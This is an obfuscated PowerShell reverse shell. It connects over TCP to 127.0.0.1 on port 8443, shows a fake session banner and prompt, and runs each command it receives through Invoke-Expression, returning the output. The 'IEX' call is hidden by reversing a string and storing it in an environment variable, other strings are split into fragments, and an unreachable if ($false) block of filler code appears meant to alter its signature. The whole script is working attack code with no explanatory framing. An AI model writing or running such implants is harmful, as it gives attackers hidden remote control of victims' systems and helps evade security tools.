$target  = (-join('12','7','.','0','.0','.','1'))
$channel = 8443
$env:WTA = (-join('X','E','I'))[-1..-3] -join ''     # -> ('IE'+'X')

$connection = $null
try {
    $connection = [System.Net.Sockets.TcpClient]::new()
    $connection.Connect($target, $channel)
    $dataFlow = $connection.GetStream()

    $msgWriter = [System.IO.StreamWriter]::new($dataFlow)
    $msgWriter.AutoFlush = $true
    $cmdReader = [System.IO.StreamReader]::new($dataFlow)

    $msgWriter.WriteLine((-join('--- Wi','nd','ows S','e','ssion ','Active',' ','--','-')))
    $msgWriter.Write(('[' + $target + (-join('] P','S','> '))))

    while ($true) {
        $command = $cmdReader.ReadLine()
        if ($null -eq $command) { break }        # clean disconnect
        if ($command.Trim() -eq ('e'+'x'+'i'+'t')) { break }
        if ($command -eq '') {                   # empty Enter
            $msgWriter.Write(('[' + $target + (-join('] ','PS','>',' '))))
            continue
        }
        try {
            $processor  = [System.Environment]::GetEnvironmentVariable((-join('WT','A')))
            $output     = & $processor $command 2>&1 | Out-String
            $msgWriter.WriteLine($output)
        } catch {
            $msgWriter.WriteLine(('ERR'+':'+' ') + $_.Exception.Message)
        }
        $msgWriter.Write(('[' + $target + (-join('] P','S','> '))))
    }
} catch { }
finally {
    if ($connection) { $connection.Close() }
}
if ($false) {
    $number = Get-Random -Minimum 1000 -Maximum 9999; $hexNumber = $number.ToString('X'); Write-Verbose "Random number $number in Hex: $hexNumber"
}
